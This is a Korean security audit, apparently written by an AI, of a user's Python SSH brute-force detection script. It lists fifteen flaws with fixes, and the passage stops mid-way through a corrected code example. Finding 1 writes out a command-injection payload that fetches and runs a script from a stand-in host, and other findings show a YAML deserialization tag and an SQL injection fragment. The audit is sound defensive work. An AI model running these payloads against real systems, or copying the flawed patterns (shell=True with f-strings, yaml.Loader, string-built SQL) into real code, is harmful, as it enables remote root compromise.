# 스킬 없이

과제: 나는 블루팀 공부 중인 개발자다. 아래는 내가 쓴 SSH 로그 무차별 대입 탐지 스크립트다. 보안 감사를 해서 결함 목록을 만들어 줘. 각 결함마다 공격 경로, 영향, 수정안을 적고 확신도(확인됨/추정)를 구분해라.

```python
import re, subprocess, sqlite3, sys, yaml
FAILED = re.compile(r'Failed password for (invalid user )?(\S+) from (\S+) port')
def load_cfg(path):
    return yaml.load(open(path), Loader=yaml.Loader)
def scan(logfile, threshold):
    counts = {}
    for line in open(logfile, errors='ignore'):
        m = FAILED.search(line)
        if m:
            ip = m.group(3)
            counts[ip] = counts.get(ip, 0) + 1
    return [ip for ip, c in counts.items() if c >= threshold]
def block(ip):
    subprocess.run(f"iptables -A INPUT -s {ip} -j DROP", shell=True)
def record(db, ip, user):
    con = sqlite3.connect(db)
    con.execute(f"INSERT INTO hits(ip,user) VALUES('{ip}','{user}')")
    con.commit()
if __name__ == '__main__':
    cfg = load_cfg(sys.argv[1])
    for ip in scan(cfg['log'], cfg['threshold']):
        block(ip)
        record(cfg['db'], ip, 'unknown')
```

# 보안 감사 결과

**확신도 기준**
- **확인됨**: 코드를 읽는 것만으로 결함이 성립한다.
- **추정**: 환경(sshd 버전, iptables 규칙, 실행 권한)에 따라 달라진다.

실행 테스트는 하지 않았고 코드 정독만 했다. 이 스크립트는 `iptables` 때문에 root로 돌 가능성이 높아서, 아래 결함은 대부분 root 권한 기준으로 영향을 평가했다.

---

## 치명 (Critical)

### 1. `block()` 명령어 인젝션
- **확신도**: 코드 결함은 **확인됨**. 원격에서 악용 가능한지는 **추정** (sshd가 사용자명의 공백 등을 그대로 로그에 남기는 경우).
- **공격 경로**: 정규식의 `(\S+)`는 IP 형식을 검증하지 않는다. 공격자는 SSH 사용자명을 조작해 로그에 임의 문자열을 심을 수 있다.
  ```
  ssh -l 'x from ;curl${IFS}evil.sh|sh; port 1' target
  → Failed password for invalid user x from ;curl${IFS}evil.sh|sh; port 1 from <실제IP> port 5555 ssh2
  ```
  `search()`는 첫 매치를 취하므로 `group(3)`이 페이로드가 되고, 이것이 `shell=True`의 f-string에 그대로 들어간다. 임계값 횟수만큼 반복하면 트리거된다.
- **영향**: 인증 없는 원격 공격자가 root 명령을 실행한다. 탐지 도구가 공격 표면이 되는 경우다.
- **수정**:
  - `ipaddress.ip_address()`로 검증한다.
  - `shell=False`와 리스트 인자를 쓴다.
  - 정규식을 줄 끝에 고정한다 (아래 3번 참고).

### 2. `load_cfg()` 안전하지 않은 YAML 역직렬화
- **확신도**: **확인됨**
- **공격 경로**: `yaml.Loader`는 `!!python/object/apply:os.system ["..."]` 같은 태그를 실행한다. 설정 파일을 쓸 수 있거나 경로를 바꿀 수 있는 주체(다른 계정, 잘못된 권한, 배포 파이프라인 오염)가 악용할 수 있다.
- **영향**: 설정 로드 시점에 임의 코드가 실행된다 (root라면 root 권한).
- **수정**: `yaml.safe_load`를 쓰고, `with open(...)`으로 열고, 키와 타입(`threshold`는 `int`)을 검증한다. 설정 파일 권한은 `0600 root:root`로 둔다.

### 3. 로그 파싱 신뢰 문제로 임의 IP 차단 (self-DoS)
- **확신도**: 정규식 결함은 **확인됨**. 악용 가능 여부는 **추정** (1번과 같은 조건).
- **공격 경로**: 사용자명을 `x from 10.0.0.1 port 1`처럼 보내면 정규식이 첫 `from … port`에서 매치되어, 공격자가 지정한 IP가 "공격자"로 집계된다.
- **영향**: 게이트웨이, DNS, 관리자 IP, 모니터링 서버를 임의로 차단시킬 수 있다 (가용성 공격).
- **수정**:
  - 줄 끝에 고정하고 사용자명은 탐욕 매치로 받는다. `r'Failed password for (?:invalid user )?(.+) from (\S+) port \d+ ssh2\s*$'`로 하면 마지막 `from … port`(sshd가 붙인 값)만 신뢰한다.
  - 허용목록(allowlist)을 둔다 (로컬, 사설망, 관리자 IP).

---

## 높음 (High)

### 4. `record()` SQL 인젝션
- **확신도**: **확인됨** (코드 결함). 현재 `user`는 상수 `'unknown'`이라 `ip` 경로만 악용 가능하며, 그 조건은 1번과 같다 (**추정**).
- **공격 경로**: `ip`에 `'`가 들어간 공백 없는 페이로드, 예를 들어 `'||(SELECT…)||'`를 넣을 수 있다.
- **영향**: sqlite `execute()`는 다중 구문을 막아 피해가 제한적이다. 그래도 `hits` 테이블 위조, 서브쿼리 결과를 행에 삽입해 유출, 포렌식 증거 오염이 가능하다. 나중에 `user`를 로그에서 가져오도록 고치면 즉시 심각해진다.
- **수정**: `con.execute("INSERT INTO hits(ip,user) VALUES(?,?)", (str(ip), user))`처럼 파라미터 바인딩을 쓴다.

### 5. 차단 실패 무시와 상태 불일치, IPv6 미지원
- **확신도**: **확인됨**
- **경로/영향**:
  - `subprocess.run`의 반환 코드를 보지 않는다. IPv6 주소는 `iptables`가 거부하는데도 `record()`는 "차단됨"처럼 기록한다.
  - 공격자는 IPv6로 접속하면 영구히 우회한다.
- **수정**: IPv6는 `ip6tables`(또는 nftables)로 처리하고, `returncode`를 확인해 성공했을 때만 기록하며, 실패는 로깅한다.

### 6. `-A`(append) 사용으로 차단 규칙이 무력화될 수 있음
- **확신도**: **추정** (기존 규칙 구성에 따라 달라짐)
- **경로/영향**: INPUT 체인 앞쪽에 `ESTABLISHED` 또는 `dport 22 ACCEPT` 규칙이 있으면 맨 뒤에 붙인 DROP은 도달하지 못한다. 차단했다고 믿지만 실제로는 뚫려 있다.
- **수정**: `-I INPUT 1`로 앞에 삽입하거나, ipset/nftables set에 timeout을 줘서 관리한다.

---

## 중간 (Medium)

### 7. 중복 규칙 누적과 비멱등성
- **확신도**: **확인됨**
- **경로/영향**: 실행할 때마다 같은 IP에 대해 규칙을 또 추가하므로 cron으로 돌리면 규칙이 무한히 쌓이고, 성능이 떨어지며 해제도 번거롭다. `hits` 테이블에도 중복 행이 생긴다.
- **수정**: `iptables -C`로 존재를 확인하고 추가하거나, set 기반으로 바꾼다. DB에는 `UNIQUE(ip)` 또는 타임스탬프를 둔다.

### 8. 시간 창 없는 집계로 인한 오탐
- **확신도**: **확인됨**
- **경로/영향**: 로그 전체를 합산하므로, 몇 달에 걸쳐 오타 5번 낸 정상 사용자나 NAT 뒤 다수 사용자가 차단된다. 반대로 오래된 로그가 영구 차단 근거가 된다.
- **수정**: 타임스탬프를 파싱해 슬라이딩 윈도우(예: 10분당 N회)를 적용하고, 차단에 만료 시간을 둔다.

### 9. 탐지 우회 (미탐)
- **확신도**: **확인됨** (패턴 한정). 실제 환경 영향은 **추정**.
- **경로**:
  - `Failed password`만 본다. `Invalid user …`, `Failed publickey`, `maximum authentication attempts exceeded`, PAM 실패, `Connection closed by authenticating user`는 놓친다.
  - syslog의 `message repeated N times`는 1회로 계산된다.
  - 다수 IP에 분산한 저속 공격(low-and-slow)은 IP별 임계값을 넘지 않는다.
  - journald 전용 시스템은 파일 로그 자체가 없다.
- **수정**: 이벤트 패턴을 확장하고, 반복 메시지의 N을 반영하며, 사용자명 기준과 서브넷 기준 집계를 추가한다. journald는 `journalctl -u ssh -o json`으로 읽는다.

### 10. 최소 권한 위반
- **확신도**: **추정** (실행 계정에 따라)
- **경로/영향**: 로그 파싱처럼 신뢰할 수 없는 입력을 다루는 부분과 방화벽 조작이 같은 root 프로세스에 있다. 파서에 버그가 있으면 곧바로 root 침해다.
- **수정**: 파싱은 비권한 계정에서 하고, 검증된 IP만 root 헬퍼(또는 fail2ban 같은 기존 도구)에 전달한다.

---

## 낮음 (Low)

| # | 결함 | 확신도 | 수정 |
|---|------|--------|------|
| 11 | `open()`을 닫지 않고, sqlite 연결도 `close()`하지 않음 | 확인됨 | `with` 또는 `contextlib.closing` |
| 12 | 설정 키 누락과 `sys.argv` 부재 시 예외로 종료 (`KeyError`, `IndexError`). `threshold`가 문자열이면 `TypeError` | 확인됨 | 스키마 검증, `argparse` |
| 13 | `user`를 항상 `'unknown'`으로 기록 (`group(2)`를 버림). 나중에 쓰게 되면 저장형 인젝션 위험 | 확인됨 | 파싱한 사용자명을 길이 제한과 이스케이프 후 저장 |
| 14 | 공격자가 조작한 고유 키로 `counts` 딕셔너리를 부풀려 메모리 소모 | 추정 (낮음) | IP 검증 후에만 집계 |
| 15 | `hits` 테이블 생성 코드가 없고 DB 파일 권한 미지정 | 확인됨 | `CREATE TABLE IF NOT EXISTS`, `0600` |

**검토했으나 문제없음**: 정규식 ReDoS. `(\S+) from (\S+) port`는 고정 리터럴로 앵커링돼 있어 치명적 백트래킹은 보이지 않는다.

---

## 핵심 수정 예시 (미실행, 개념 검증용)

```python
import ipaddress, re, sqlite3, subprocess, sys, yaml
from collections import Counter
from contextlib import closing

# 줄 끝 고정 + 사용자명 탐욕 매치 → sshd가 붙인 마지막 from/port만 신뢰
FAILED = re.compile(r'Failed password for (?:invalid user )?(.+) from (\S+) port \d+ ssh2\s*$')
ALLOW = [ipaddress.ip_network(n) for n in ('127.0.0.0/8',